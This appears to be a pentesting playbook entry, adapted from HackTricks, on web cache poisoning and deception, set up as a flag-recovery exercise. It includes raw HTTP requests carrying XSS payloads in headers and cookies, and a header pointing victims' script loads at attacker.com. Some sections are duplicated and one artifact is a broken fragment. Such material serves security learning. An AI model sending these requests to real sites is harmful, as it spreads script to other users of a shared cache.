# Cache Poisoning and Cache Deception

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-794148EC0606B8EA`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/cache-deception/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/cache-deception/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

What is the difference between web cache poisoning and web cache deception? In web cache poisoning, the attacker causes the application to store some malicious content in the cache, and this content is served from the cache to other application users. In web cache deception, the attacker causes the application to store some sensitive content belonging to another user in the cache, and the attacker then retrieves this content from the cache.

## Concept

What is the difference between web cache poisoning and web cache deception? In web cache poisoning, the attacker causes the application to store some malicious content in the cache, and this content is served from the cache to other application users. In web cache deception, the attacker causes the application to store some sensitive content belonging to another user in the cache, and the attacker then retrieves this content from the cache.

## Objective

Reproduce the documented solution for Cache Poisoning and Cache Deception and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Discovery: Identify and evaluate unkeyed inputs
- Easiest example
- Using web cache poisoning to exploit cookie-handling vulnerabilities
- Using multiple headers to exploit web cache poisoning vulnerabilities

## Tools

ffuf, file

## Phases

### recon: Discovery: Identify and evaluate unkeyed inputs

You could use Param Miner to brute-force parameters and headers that may be changing the response of the page. For example, a page may be using the header X-Forwarded-For to indicate the client to load the script from there:

Documented artifact:
/resources/js/tracking.js">

### analysis: Easiest example

A header like X-Forwarded-For is being reflected in the response unsanitized.\ You can send a basic XSS payload and poison the cache so everybody that accesses the page will be XSSed: _Note that this will poison a request to /en?region=uk not to /en_

Documented artifact:
GET /en?region=uk HTTP/1.1
Host: innocent-website.com
X-Forwarded-Host: a.">alert(1)"

### exploitation: Using web cache poisoning to exploit cookie-handling vulnerabilities

Cookies could also be reflected on the response of a page. If you can abuse it to cause an XSS for example, you could be able to exploit XSS in several clients that load the malicious cache response. Note that if the vulnerable cookie is very used by the users, regular requests will be cleaning the cache.

Documented artifact:
GET / HTTP/1.1
Host: vulnerable.com
Cookie: session=VftzO7ZtiBj5zNLRAuFpXpSQLjS4lBmU; fehost=asd"%2balert(1)%2b"

### exploitation: Using multiple headers to exploit web cache poisoning vulnerabilities

Sometimes you will need to exploit several unkeyed inputs to be able to abuse a cache. For example, you may find an Open redirect if you set X-Forwarded-Host to a domain controlled by you and X-Forwarded-Scheme to http.If the server is forwarding all the HTTP requests to HTTPS and using the header X-Forwarded-Scheme as the domain name for the redirect. You can control where the page is pointed by the redirect.

Documented artifact:
GET /resources/js/tracking.js HTTP/1.1
Host: acc11fe01f16f89c80556c2b0056002e.web-security-academy.net
X-Forwarded-Host: ac8e1f8f1fb1f8cb80586c1d01d500d3.web-security-academy.net/
X-Forwarded-Scheme: http

### exploitation: Exploiting with limited `Vary`header

If you found that the X-Host header is being used as domain name to load a JS resource but the Vary header in the response is indicating User-Agent. Then, you need to find a way to exfiltrate the User-Agent of the victim and poison the cache using that user agent:

Documented artifact:
GET / HTTP/1.1
Host: vulnerbale.net
User-Agent: THE SPECIAL USER-AGENT OF THE VICTIM
X-Host: attacker.com

### analysis: Fat Get

Send a GET request with the request in the URL and in the body. If the web server uses the one from the body but the cache server caches the one from the URL, anyone accessing that URL will actually use the parameter from the body. Like the vuln James Kettle found at the Github website: There it a portswigger lab about this: https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-fat-get

Documented artifact:
GET /contact/report-abuse?report=albinowax HTTP/1.1
Host: github.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 22

report=innocent-victim

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/cache-deception/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/cache-deception/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
